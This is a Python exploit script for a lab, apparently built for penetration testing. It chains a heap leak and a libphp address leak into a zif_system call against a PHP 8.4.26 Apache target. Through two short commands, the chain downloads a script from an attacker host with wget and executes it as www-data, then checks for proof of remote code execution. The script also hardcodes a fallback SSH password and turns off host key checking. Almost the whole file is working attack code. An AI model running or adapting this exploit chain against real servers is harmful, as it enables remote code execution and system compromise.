#!/usr/bin/env python3
"""php2shell against the shipped `php-8.4.26-bookworm-amd64` profile.

The web tier runs the official `php:8.4.26-apache` artifact, so the toolkit's
own calibration applies unchanged:

    stage 1  841 fields of 79 bytes   -> heap chunk
    stage 2  t=406 v=16               -> libphp base
    stage 3  pads 31x31 x6, carrier    -> zif_system call

The carrier is 15 bytes, so a command is limited to 14. That is not enough to
drop a file, but it is enough to bootstrap, two commands at a time:

    wget -P/tmp a      (13 bytes) download http://a/ into the worker's /tmp
    sh /tmp/index*     (13 bytes) execute it as www-data

`a` is a lab hosts alias for the attacker box. The download and the run must
both happen inside the Apache worker: the unit sets PrivateTmp=yes, so the
worker's /tmp is not the /tmp anyone else sees. The fetched script therefore
writes its proof into the document root, where the attacker can read it over
HTTP.

Usage:
    python3 attack/php2shell-lab.py --target http://10.0.0.1:443/index.php
"""
from __future__ import annotations

import argparse
import importlib.util
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.join(HERE, "php2shell", "vendor", "php2shell-upstream")
TOOLS = os.path.join(HERE, "php2shell", "tools")

# From profiles/8.4.26-bookworm-amd64.json (verified against the image).
STAGE1_N, STAGE1_LEN = 841, 79
STAGE2_T, STAGE2_V = 406, 16
HTDATA = 0x690D8
PADS = [(31, 31)] * 6

MAX_CMD = 14
CMD_FETCH = "wget -P/tmp a"
CMD_RUN = "sh /tmp/index*"


def load(path: str, name: str):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    sys.path.insert(0, os.path.dirname(path))
    spec.loader.exec_module(mod)
    return mod


def read_offsets() -> dict[str, int]:
    vals: dict[str, int] = {}
    path = os.path.join(REPO, "out", "offsets.env")
    if os.path.exists(path):
        for line in open(path, encoding="utf-8"):
            if "=" in line and not line.lstrip().startswith("#"):
                k, v = line.strip().split("=", 1)
                vals[k.strip()] = int(v.strip(), 0)
    return vals


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://10.0.0.1:443/index.php")
    ap.add_argument("--proof-path", default="/p.txt",
                    help="path in the document root that the payload writes")
    ap.add_argument("--retries", type=int, default=4)
    ap.add_argument("--restart-service", default="",
                    help="ssh user@host whose apache2 is restarted first")
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()

    for c in (CMD_FETCH, CMD_RUN):
        assert len(c) <= MAX_CMD, c

    cal = load(os.path.join(TOOLS, "php2shell_calibrate.py"), "cal")
    up = load(os.path.join(REPO, "exploit.py"), "p2s")
    log = (lambda *a: None) if args.quiet else print

    env = read_offsets()
    zif_off = env.get("ZIF_OFFSET", 0x465370)
    dtor_off = env.get("DTOR_OFFSET", 0x65EB60)

    t = up.Target(args.target, verbose=not args.quiet)
    ex = up.Exploit(t, cmd=CMD_FETCH, zif_offset=zif_off,
                    dtor_offset=dtor_off, htdata_offset=HTDATA,
                    verbose=not args.quiet, profile="bookworm")
    ex.stage3_pads = list(PADS)

    if args.restart_service:
        import subprocess
        log(f"[*] restarting apache on {args.restart_service}")
        subprocess.run(
            ["sshpass", "-p", os.environ.get("LAB_PASS", "SecureCorp2024"),
             "ssh", "-o", "StrictHostKeyChecking=no",
             "-o", "PubkeyAuthentication=no", args.restart_service,
             "systemctl restart apache2"],
            check=False, capture_output=True, timeout=120)
        time.sleep(3)

    chunk = 0
    for attempt in range(1, args.retries + 1):
        ex.rotate()
        chunk = ex.stage1()
        if chunk:
            log(f"[*] stage 1: chunk=0x{chunk:x} (attempt {attempt})")
            break
    if not chunk:
        print("HEAP_LEAK_FAILED", file=sys.stderr)
        return 1

    ex.rotate()
    lib = 0
    for attempt in range(1, args.retries + 1):
        lib = ex.stage2()
        if lib:
            log(f"[*] stage 2: libphp=0x{lib:x} (attempt {attempt})")
            break
        ex.rotate()
    if not lib:
        print("LIBPHP_LEAK_FAILED", file=sys.stderr)
        return 1

    htdata = chunk + HTDATA
    zif = lib + zif_off
    log(f"[*] stage 3: htdata=0x{htdata:x} zif=0x{zif:x}")

    # Bootstrap then run. Each attempt is two exploit requests against the same
    # worker: fetch the payload into its private /tmp, then execute it. Both
    # steps are retried together, because a failed stage-3 attempt costs the
    # worker and the retry needs a fresh fetch as well.
    base = args.target.rsplit("/", 1)[0]
    url = base + args.proof_path if args.proof_path.startswith("/") else None

    for attempt in range(1, args.retries + 3):
        ex.cmd = CMD_FETCH.encode()
        ex.stage3(htdata, zif)
        time.sleep(0.4)
        ex.cmd = CMD_RUN.encode()
        ex.stage3(htdata, zif)
        time.sleep(0.8)

        proof = ""
        if url:
            try:
                import urllib.request
                with urllib.request.urlopen(url, timeout=10) as r:
                    proof = r.read().decode("utf-8", "replace").strip()
            except OSError:
                proof = ""
        if "uid=" in proof:
            print(f"[+] RCE CONFIRMED (attempt {attempt}):\n{proof}")
            return 0
        log(f"[-] attempt {attempt}: no proof at {url}")
        ex.rotate()

    print("EXPLOIT_FAILED", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
